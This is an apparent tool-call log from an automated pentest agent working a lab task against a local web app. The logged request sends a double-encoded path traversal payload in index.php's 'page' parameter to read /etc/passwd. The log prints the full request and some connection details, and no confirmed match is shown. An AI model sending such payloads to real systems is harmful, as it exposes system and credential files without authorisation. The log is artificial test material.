# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Call ID**: 3ELinSfK73UTJICowtZ7p4SPTwd

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: 'root:'
method: GET
query-params: page=%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32794/index.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32794/index.php)
[info] request packet (327 bytes):
GET /index.php?page=%25252e%25252e%25252f%25252e%25252e%25252f%25252e%25252e%25252f%25252e%25252e%25252f%25252e%25252e%25252f%25252e%25252e%25252fetc%25252fpasswd HTTP/1.1
Host: 127.0.0.1:32794
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32794 is open
[info] dns: 148ns, connect: 240.437µs, server: 1.524793ms, total: 2.458512ms
[info] response: HTTP/1.1 200 OK (body size: 9430)
[info] request packet [size:327] saved to /home/djx/yakit-projects/temp/http-request-3432284038.txt
[info] response packet [size:9610] saved to /home/djx/yakit-projects/temp/http-response-563472978.txt
[info] response packet too large (9610 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: root:
``````````

## STDERR

(empty)
